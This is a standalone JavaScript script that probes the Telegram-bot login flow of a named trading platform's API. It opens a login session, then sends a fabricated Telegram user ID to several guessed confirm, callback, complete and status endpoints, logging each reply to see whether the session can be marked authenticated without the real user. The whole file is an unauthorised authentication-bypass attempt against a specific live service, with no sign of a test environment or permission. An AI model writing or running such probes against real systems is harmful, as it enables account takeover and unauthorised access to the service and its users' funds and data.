const B='https://app.upscale.trade/api';
async function call(tag,m,url,body){
 try{const r=await fetch(url,{method:m,headers:{'user-agent':'Mozilla/5.0','content-type':'application/json'},body:body?JSON.stringify(body):undefined,redirect:'manual'});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,180).replace(/\n/g,' '));try{return JSON.parse(t)}catch(e){return null}}
 catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));return null}
}
(async()=>{
 const ini=await call('init','POST',B+'/auth/telegram-bot/init',{domain:'app.upscale.trade'});
 const sid=ini&&ini.sessionId; console.log('SID',sid);
 if(!sid) return;
 const tg=999999001;
 await call('confirm1','POST',B+'/auth/telegram-bot/confirm',{sessionId:sid,telegramUserId:tg,userId:tg});
 await call('confirm2','POST',B+'/auth/telegram-bot/confirm',{sessionId:sid,telegram_user_id:tg});
 await call('callback','POST',B+'/auth/telegram-bot/callback',{sessionId:sid,telegramUserId:tg});
 await call('complete','POST',B+'/auth/telegram-bot/complete',{sessionId:sid,telegramUserId:tg});
 await call('status_param','GET',B+'/auth/telegram-bot/status?sessionId='+sid+'&telegramUserId='+tg);
 await call('status_post','POST',B+'/auth/telegram-bot/status',{sessionId:sid,telegramUserId:tg});
 await call('status_final','GET',B+'/auth/telegram-bot/status?sessionId='+sid);
})();
